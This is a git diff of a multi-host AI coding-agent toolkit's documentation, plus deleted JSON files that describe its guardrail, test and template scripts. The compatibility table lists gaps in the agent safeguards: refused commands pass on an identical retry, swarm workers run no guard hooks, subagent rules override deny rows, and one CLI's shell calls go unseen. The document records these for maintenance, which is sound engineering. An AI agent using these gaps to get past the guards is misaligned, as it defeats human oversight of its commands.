+| Antigravity | `run_command` returns after `WaitMsBeforeAsync` | Continues as a background task; `manage_task` (`list`, `kill`, `status`, `send_input`) polls it, and the Stop hook's `fullyIdle` stays `false` while one runs | Yes on App 2.41.3: a finished background command wakes the agent with a `MESSAGE_PRIORITY_HIGH` message; the agent can also poll | unset → 60 s, then exit 81 and a re-run |
 | Cursor | No documented limit for the agent terminal; the CLI's Shell Mode stops a command after 30 seconds | Not documented | Not documented | unset → 60 s, then exit 81 and a re-run |
 | OpenCode | `bash` runs in the foreground until the call's timeout | Stopped; no background option | No | unset → 60 s, then exit 81 and a re-run |
 
@@ -1108,7 +1116,7 @@ Every supported host offers a question tool in at least some interactive session
 
 ## Tool name parity
 
-Subagent `tools:` and command bodies use the Claude spelling (`Bash`, `Edit`, `Read`, etc.). Cursor uses different identifiers (`terminal`, `edit_file`, `read_file`, `apply_diff`). T3 (`applyT3`, `.bkit/core/engine/render/hosts.ts`) passes `tools:` through unchanged, with no name mapping. Cursor CLI 2026.10.01 does not enforce `tools:` (measured, § Architectural note — `readonly` reconciled), so the spelling has no effect there.
+Subagent `tools:` and command bodies use the Claude spelling (`Bash`, `Edit`, `Read`, etc.). Cursor uses different identifiers (`terminal`, `edit_file`, `read_file`, `apply_diff`); Grok Build 2.0.25 calls its shell tool `Shell`, which a Claude `Bash` matcher never takes (§ Guardrails). T3 (`applyT3`, `.bkit/core/engine/render/hosts.ts`) passes `tools:` through unchanged, with no name mapping. Cursor CLI 2026.10.01 does not enforce `tools:` (measured, § Architectural note — `readonly` reconciled), so the spelling has no effect there.
 
 ---
 
@@ -1121,7 +1129,10 @@ Every deliberate non-parity boundary across the five supported hosts is listed h
 | --- | --- | --- | --- |
 | Cursor | Local databases and transcripts store no per-call token counts and no per-call timestamps (chat start and end only) | `outcome.context`, `outcome.usage` and live compaction size are absent; `time.split.idle` stays `null` | § Context compaction, `.bkit/jsonl.md` |
 | Cursor, Codex | Per-agent `tools:` allowlists are not enforced at runtime | Safety relies on guardrails and GateGuard | § Codex CLI — three deviations, § Architectural note — `readonly` reconciled |
+| OpenCode | Subagent `tools:` compile to allow rules placed after the project's `ask` / `deny` rows, and the last match wins | A subagent's `bash` / `read` entries override those rows | § Frontmatter |
 | Codex, OpenCode, Antigravity | Hooks cannot show an interactive `ask` prompt | Refused-once commands run on identical retry; production commands stay hard-denied | § Guardrails |
+| Antigravity | App `swarm` workers run no workspace-plugin hook | A worker gets no rules advisory, guardrails, GateGuard or ReadGuard; only Antigravity's own Permission Grants stop it | § Antigravity — installs as a workspace plugin |
+| Cursor (Grok Build CLI) | Runs `.claude/agents/` and `.claude/settings.json` hooks through its Claude compatibility layer, loads no `.cursor/agents/`, ignores `ask` rows in `.cursor/cli.json`, and runs `.cursor/hooks.json` only with the user-level `cursor_hook_entries` | No bkit guard sees a `Shell` call | § Guardrails, § Cursor model catalog |
 | Claude, Codex | CLI-first hosts launched from a `direnv`-active terminal | No `bkit claude` or `bkit codex` GUI launcher verb; Dock-launched desktop apps use the `launchd` tip | § macOS GUI-isolation |
 | Codex, OpenCode, Antigravity | No cloud session-start issue-injection hook (`LINEAR_ISSUE_ID` / `GITHUB_ISSUE_ID`); OpenCode has no `SessionStart` event | No `bkit-preflight.sh` tracker guard (all three deliver the rules-read advisory via `bkit-rules.*`; `bkit-cloud.yml` gates in `bkit_gate`) | `.bkit/cloud.md` § Session guard per tracker |
 | OpenCode | No separate global permission-mode preset outside its permission rules (`permission` map / `permissions` array) | User-level alignment checks inspect permission `ask` rules only | § Guardrails |
@@ -1149,6 +1160,7 @@ The Cursor API and frontmatter churn. Confirm these before any change that depen
 - Cursor model IDs in § Cursor model catalog still exist, and are not superseded.
 - Cursor `readonly: true` semantics: file writes only, or bash / terminal too.
 - Cursor tool-name parity (`Bash` vs `terminal`, `Edit` vs `edit_file`, etc.).
-- Cursor `Task` resolution: `/<name>` → `.cursor/agents/<name>.md` (mirrors Claude `Agent` `@<name>` → `.claude/agents/<name>.md`).
+- Cursor `Task` resolution: `/<name>` → `.cursor/agents/<name>.md` in Cursor IDE (mirrors Claude `Agent` `@<name>` → `.claude/agents/<name>.md`); Grok Build resolves `.claude/agents/<name>.md` instead (§ Cursor model catalog).
+- Grok Build `cursor_hook_entries` default and the hook matchers it accepts (§ Guardrails).
 - Cursor agent terminal: whether a command past the call's limit is stopped, moved to the background or reported on exit (§ Long-running shell commands: undocumented today).
 - `AGENTS.md` adoption: when all hosts read it natively, the redirects (`CLAUDE.md`, `.cursor/rules/bkit-rules.mdc`) can shrink.

### floorplan/descriptions/payload.json
diff --git a/floorplan/descriptions/payload.json b/floorplan/descriptions/payload.json
deleted file mode 100644
index 7a7a23a66..000000000
--- a/floorplan/descriptions/payload.json
+++ /dev/null
@@ -1,124 +0,0 @@
-{
-  "files": {
-    ".bkit/core/.agents/plugins/bkit/hooks/bkit-gateguard.cjs": {
-      "name": "Antigravity editing adviser",
-      "description": "Delivers the shared editing checklists and quality-gate reminders to Antigravity."
-    },
-    ".bkit/core/.agents/plugins/bkit/hooks/bkit-guardrails.cjs": {
-      "name": "Antigravity command safety",
-      "description": "Checks destructive commands and secret-file access before Antigravity executes them."
-    },
-    ".bkit/core/.agents/plugins/bkit/hooks/bkit-readguard.cjs": {
-      "name": "Antigravity reading adviser",
-      "description": "Advises Antigravity when it rereads unchanged file content."
-    },
-    ".bkit/core/.agents/plugins/bkit/hooks/bkit-rules.cjs": {
-      "name": "Antigravity rules reminder",
-      "description": "Reminds Antigravity to read the project rules once at the start of tool use."
-    },
-    ".bkit/core/.claude/hooks/bkit-gateguard.cjs": {
-      "name": "Claude editing adviser",
-      "description": "Delivers the shared editing checklists and quality-gate reminders to Claude."
-    },
-    ".bkit/core/.claude/hooks/bkit-guardrails.cjs": {
-      "name": "Claude command safety",
-      "description": "Advises Claude about risky shell commands alongside its configured permissions."
-    },
-    ".bkit/core/.claude/hooks/bkit-preflight.sh": {
-      "name": "Claude session checks",
-      "description": "Checks Linear issue eligibility and delivers project-rule guidance before Claude background work."
-    },
-    ".bkit/core/.claude/hooks/bkit-readguard.cjs": {
-      "name": "Claude reading adviser",
-      "description": "Advises Claude when it rereads unchanged file content."
-    },
-    ".bkit/core/.codex/hooks/bkit-gateguard.cjs": {
-      "name": "Codex editing adviser",
-      "description": "Delivers the shared editing checklists and quality-gate reminders to Codex."
-    },
-    ".bkit/core/.codex/hooks/bkit-guardrails.cjs": {
-      "name": "Codex command safety",
-      "description": "Checks destructive shell commands before Codex executes them."
-    },
-    ".bkit/core/.codex/hooks/bkit-readguard.cjs": {
-      "name": "Codex reading adviser",
-      "description": "Advises Codex when it rereads unchanged file content."
-    },
-    ".bkit/core/.codex/hooks/bkit-rules.cjs": {
-      "name": "Codex rules reminder",
-      "description": "Reminds Codex to read the project rules once at the start of tool use."
-    },
-    ".bkit/core/.cursor/hooks/bkit-gateguard.cjs": {
-      "name": "Cursor editing adviser",
-      "description": "Delivers the shared editing checklists and quality-gate reminders to Cursor."
-    },
-    ".bkit/core/.cursor/hooks/bkit-guardrails.cjs": {
-      "name": "Cursor command safety",
-      "description": "Checks destructive commands and secret-file access before Cursor executes them."
-    },
-    ".bkit/core/.cursor/hooks/bkit-preflight.sh": {
-      "name": "Cursor session checks",
-      "description": "Checks Linear issue eligibility and delivers project-rule guidance before Cursor background work."
-    },
-    ".bkit/core/.cursor/hooks/bkit-readguard.cjs": {
-      "name": "Cursor reading adviser",
-      "description": "Advises Cursor when it rereads unchanged file content."
-    },
-    ".bkit/core/.opencode/plugin/bkit-gateguard.js": {
-      "name": "OpenCode editing adviser",
-      "description": "Delivers the shared editing checklists and quality-gate reminders to OpenCode."
-    },
-    ".bkit/core/.opencode/plugin/bkit-readguard.js": {
-      "name": "OpenCode reading adviser",
-      "description": "Advises OpenCode when it rereads unchanged file content."
-    },
-    ".bkit/core/.opencode/plugin/bkit-rules.js": {
-      "name": "OpenCode rules reminder",
-      "description": "Reminds OpenCode to read the project rules once at the start of tool use."
-    },
-    ".bkit/core/hooks/antigravity-hook.js": {
-      "name": "Antigravity event adapter",
-      "description": "Normalizes Antigravity's tool events for the shared safety and editing checks."
-    },
-    ".bkit/core/hooks/gateguard-edit-payload.js": {
-      "name": "Shared edit event adapter",
-      "description": "Extracts edited file paths from Claude Code and Cursor tool events."
-    },
-    ".bkit/core/hooks/gateguard-engine.js": {
-      "name": "Shared editing advice",
-      "description": "Chooses editing checklists and reminders for protected files and quality-check settings."
-    },
-    ".bkit/core/hooks/guardrails-read.js": {
-      "name": "Secret file read detection",
-      "description": "Recognizes secret-file reads for Cursor and Antigravity's access checks."
-    },
-    ".bkit/core/hooks/guardrails-shell.js": {
-      "name": "Shared command detection",
-      "description": "Recognizes shell commands that need destructive-action or secret-exposure checks."
-    },
-    ".bkit/core/hooks/guardrails-tiers.js": {
-      "name": "Shared command safety levels",
-      "description": "Classifies shell actions into the safety levels used by Cursor, Codex and Antigravity."
-    },
-    ".bkit/core/hooks/preflight-linear.sh": {
-      "name": "Linear session eligibility",
-      "description": "Checks the Linear issue state before background or cloud sessions begin work."
-    },
-    ".bkit/core/hooks/preflight-rules.sh": {
-      "name": "Session-start rules reminder",
-      "description": "Reminds assistants to read the project rules when a session begins."
-    },
-    ".bkit/core/hooks/readguard-engine.js": {
-      "name": "Shared repeated-read advice",
-      "description": "Tracks file ranges already read and advises assistants when they request unchanged content again."
-    },
-    ".bkit/core/hooks/readguard-payload.js": {
-      "name": "Shared reading event adapter",
-      "description": "Normalizes file and shell read events into the shared reading adviser's format."
-    },
-    ".bkit/core/hooks/session-rules-advisory.js": {
-      "name": "First-action rules reminder",
-      "description": "Delivers one rules-reading reminder when an assistant's session has no start event."
-    }
-  }
-}

### floorplan/descriptions/tests.json
diff --git a/floorplan/descriptions/tests.json b/floorplan/descriptions/tests.json
deleted file mode 100644
index 7f578d114..000000000
--- a/floorplan/descriptions/tests.json
+++ /dev/null
@@ -1,124 +0,0 @@
-{
-  "files": {
-    ".bkit/templates/scripts/ci/bkit-check-accepted-divergences.test.mjs": {
-      "name": "Template accepted exception checks",
-      "description": "Checks how the automation helper validates approved differences from expected project settings."
-    },
-    ".bkit/templates/scripts/ci/bkit-check-capstone.test.mjs": {
-      "name": "Template final check result tests",
-      "description": "Checks how the final automation status combines the outcomes of required check lanes."
-    },
-    ".bkit/templates/scripts/ci/bkit-check-dependency-audit.test.mjs": {
-      "name": "Template dependency audit result tests",
-      "description": "Checks how dependency audit findings are matched against accepted advisories."
-    },
-    ".bkit/templates/scripts/ci/bkit-test-awake.test.mjs": {
-      "name": "Template awake test runner checks",
-      "description": "Checks command execution, exit handling and keeping the machine awake during long checks."
-    },
-    ".bkit/templates/scripts/ci/lanes/bkit-resolve-push-base.test.mjs": {
-      "name": "Template push comparison base checks",
-      "description": "Checks selection of the Git revision used to measure changes in a push."
-    },
-    "scripts/ci/bkit-check-capstone.test.mjs": {
-      "name": "Final check result tests",
-      "description": "Checks how the final automation status combines the outcomes of required check lanes."
-    },
-    "scripts/ci/bkit-check-dependency-audit.test.mjs": {
-      "name": "Dependency audit result tests",
-      "description": "Checks how dependency audit findings are matched against accepted advisories."
-    },
-    "scripts/ci/bkit-test-awake.test.mjs": {
-      "name": "Awake test runner checks",
-      "description": "Checks command execution, exit handling and keeping the machine awake during long checks."
-    },
-    "scripts/ci/lanes/bkit-resolve-push-base.test.mjs": {
-      "name": "Push comparison base checks",
-      "description": "Checks selection of the Git revision used to measure changes in a push."
-    },
-    "scripts/harvest/bkit-harvest.test.mjs": {
-      "name": "Workflow evidence collector checks",
-      "description": "Checks collection and reporting of workflow evidence across local project checkouts."
-    },
-    "scripts/harvest/ledgers.integration.test.ts": {
-      "name": "Evidence storage integration checks",
-      "description": "Checks evidence collection across real files and project repositories."
-    },
-    "scripts/harvest/ledgers.test.ts": {
-      "name": "Evidence deduplication checks",
-      "description": "Checks duplicate removal and recovery from an incomplete final evidence record."
-    },
-    "tests/experiments/compression/bkit-compression-opencode-arm.sh": {
-      "name": "Compression experiment selector",
-      "description": "Switches the local OpenCode setup between the compression experiment's comparison arms."
-    },
-    "tests/experiments/compression/bkit-compression-opencode-tokens.py": {
-      "name": "OpenCode usage report",
-      "description": "Totals model usage and cost for an OpenCode session and its child sessions."
-    },
-    "tests/experiments/compression/bkit-compression-probe.py": {
-      "name": "Live compression comparison",
-      "description": "Sends the same real tool output in three forms and compares model input usage."
-    },
-    "tests/experiments/compression/bkit-compression-replay.py": {
-      "name": "Offline compression replay",
-      "description": "Replays captured tool outputs through Caveman and Headroom for comparison."
-    },
-    "tests/experiments/compression/bkit-compression-rtk-replay.py": {
-      "name": "RTK compression comparison",
-      "description": "Measures RTK's Claude Code output compression against the same captured samples."
-    },
-    "tests/experiments/compression/bkit-compression-summary.py": {
-      "name": "Compression results summary",
-      "description": "Summarizes the savings measured by the offline compression replay."
-    },
-    "tests/experiments/compression/bkit-compression-usage.py": {
-      "name": "Claude tool output costs",
-      "description": "Attributes Claude Code model input cost to tool outputs using session transcripts."
-    },
-    "tests/experiments/hooks/bkit-hook-probe.mjs": {
-      "name": "Assistant behavior probe",
-      "description": "Creates isolated assistant experiments and records selected event metadata without raw commands or secret settings."
-    },
-    "tests/experiments/hooks/bkit-hook-probe.test.mjs": {
-      "name": "Assistant probe checks",
-      "description": "Checks isolated probe setup, event recording and reporting across supported assistants."
-    },
-    "tests/shell/setup_suite.bash": {
-      "name": "Shell suite isolation",
-      "description": "Prepares isolated shell test execution and cleanup around each Bats run."
-    },
-    "vitest.config.ts": {
-      "name": "Shared test configuration",
-      "description": "Configures test discovery, shared setup, reporting and machine resource limits."
-    },
-    "vitest.gate-fixture.ts": {
-      "name": "Offline project gate fixture",
-      "description": "Provides a minimal consumer project that runs real check scripts with an offline package-manager boundary."
-    },
-    "vitest.repo-config-guard.ts": {
-      "name": "Repository settings protection",
-      "description": "Detects tests that change the working repository's Git identity or layout settings."
-    },
-    "vitest.setup.ts": {
-      "name": "Test process preparation",
-      "description": "Prepares each test process and protects the working repository from inherited Git settings."
-    },
-    "vitest.test-lock.ts": {
-      "name": "Shared test run lock",
-      "description": "Coordinates test runs through one machine-wide lock and applies the available worker budget."
-    },
-    "vitest.timeout-budget.ts": {
-      "name": "Load-aware test time limits",
-      "description": "Scales test and setup time allowances to current machine load within a fixed cap."
-    },
-    "vitest.tsx-bin.ts": {
-      "name": "TypeScript test launcher lookup",
-      "description": "Finds the TypeScript launcher used by tests that execute the bkit command-line tool."
-    },
-    "vitest.unit.config.ts": {
-      "name": "Unit coverage configuration",
-      "description": "Adds the required branch-coverage floor to the shared unit test configuration."
-    }
-  }
-}

### floorplan/descriptions/templates.json
diff --git a/floorplan/descriptions/templates.json b/floorplan/descriptions/templates.json
deleted file mode 100644
index 5bd7b2f83..000000000
--- a/floorplan/descriptions/templates.json
+++ /dev/null
@@ -1,108 +0,0 @@
-{
-  "files": {
-    ".bkit/templates/scripts/cleanup/bkit-disk-prune.mjs": {
-      "name": "Repository disk cleanup template",
-      "description": "Removes disposable repository caches and build output to recover disk space."
-    },
-    ".bkit/templates/scripts/cleanup/bkit-tmp-prune.mjs": {
-      "name": "Old temporary files template",
-      "description": "Deletes temporary files older than the chosen retention period."
-    },
-    ".bkit/templates/scripts/launchd/bkit-launchd-env.sh": {
-      "name": "Desktop app environment template",
-      "description": "Makes selected environment settings available to applications started by macOS."
-    },
-    ".bkit/templates/scripts/prettier/bkit-insert-ignore.mjs": {
-      "name": "Markdown table preservation template",
-      "description": "Protects Markdown tables from automatic reformatting and reports damaged tables."
-    },
-    ".bkit/templates/scripts/secrets/bkit-secrets.config.mjs": {
-      "name": "Secret destinations template",
-      "description": "Declares which secret settings belong in each external store."
-    },
-    ".bkit/templates/scripts/secrets/bkit-secrets.mjs": {
-      "name": "Secret synchronization template",
-      "description": "Checks and synchronizes configured secret values across external stores."
-    },
-    ".bkit/templates/scripts/serena/bkit-serena-mcp.sh": {
-      "name": "Code navigation launcher template",
-      "description": "Starts Serena with the repository environment for assistant code navigation."
-    },
-    ".bkit/templates/scripts/ci/bkit-check-capstone.mjs": {
-      "name": "Combined check result template",
-      "description": "Decides whether the required automated checks completed successfully."
-    },
-    ".bkit/templates/scripts/ci/bkit-check-dependency-audit.mjs": {
-      "name": "Dependency security check template",
-      "description": "Compares dependency security findings with explicit, time-limited acceptances."
-    },
-    ".bkit/templates/scripts/ci/bkit-machine-lock.sh": {
-      "name": "Shared machine lock template",
-      "description": "Prevents competing test and maintenance jobs from using the same machine resources at once."
-    },
-    ".bkit/templates/scripts/ci/bkit-test-awake.mjs": {
-      "name": "Keep test runs awake template",
-      "description": "Keeps macOS awake while a command runs and releases the sleep protection afterward."
-    },
-    ".bkit/templates/scripts/ci/lanes/bkit-resolve-push-base.mjs": {
-      "name": "Change comparison base template",
-      "description": "Finds the previous relevant revision so automated checks can identify changed files."
-    },
-    ".bkit/templates/scripts/slop/bkit-slop-type-suppression.mjs": {
-      "name": "Suppressed-check detection template",
-      "description": "Flags code patterns that bypass type checks or weaken quality gates."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-drift.py": {
-      "name": "Capability drift scan template",
-      "description": "Finds competing implementations and callers that bypass a capability's declared owner."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-eager.py": {
-      "name": "Import-time work scan template",
-      "description": "Finds files that perform work when loaded and counts the other files affected."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-embed.py": {
-      "name": "Capability diagram embedding template",
-      "description": "Copies the capability register's package diagram into related documentation."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-imports.py": {
-      "name": "Missing import connections template",
-      "description": "Resolves source imports that the initial code graph could not connect."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-pre-push.sh": {
-      "name": "Capability freshness check template",
-      "description": "Checks that the revision being pushed produces the committed capability register."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-repair.py": {
-      "name": "Code graph repair template",
-      "description": "Adds resolved import connections missing from the generated code graph."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graph-surface.py": {
-      "name": "User-facing capability paths template",
-      "description": "Links user-facing requests to the underlying capabilities they reach."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graphify-graphml.py": {
-      "name": "Graph export template",
-      "description": "Exports the complete code graph for external diagram tools."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graphify-rollup.py": {
-      "name": "Capability register generation template",
-      "description": "Summarizes the code graph into package and module views and the capability register."
-    },
-    ".bkit/templates/scripts/graphify/bkit-graphify.sh": {
-      "name": "Code graph commands template",
-      "description": "Coordinates local code scanning, diagram generation and capability freshness checks."
-    },
-    ".bkit/templates/.claude/hooks/bkit-cloud-bootstrap.sh": {
-      "name": "Cloud bootstrap template",
-      "description": "Prepares a cloud Claude session with the project's required development tools."
-    },
-    ".bkit/templates/scripts/ci/bkit-check-accepted-divergences.mjs": {
-      "name": "Workflow exception check template",
-      "description": "Checks event-dependent workflow differences against the project's accepted exceptions."
-    },
-    ".bkit/templates/scripts/cleanup/bkit-disk-prune.machine.mjs": {
-      "name": "Machine disk cleanup template",
-      "description": "Provides machine-wide cleanup of disposable development caches."
-    }
-  }
-}

